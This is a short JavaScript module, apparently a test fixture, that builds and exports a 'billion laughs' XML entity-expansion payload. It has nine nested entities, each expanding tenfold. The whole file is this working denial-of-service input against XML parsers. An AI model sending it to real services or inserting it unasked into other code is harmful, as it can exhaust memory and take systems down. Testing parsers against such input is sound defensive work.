let d = '<!DOCTYPE lolz [<!ENTITY lol "lol">'; for (let i = 1; i <= 9; i++) d += `<!ENTITY lol${i} "${`&lol${i===1?"":i-1};`.repeat(10)}">`; module.exports = d + ']><lolz>&lol9;</lolz>';
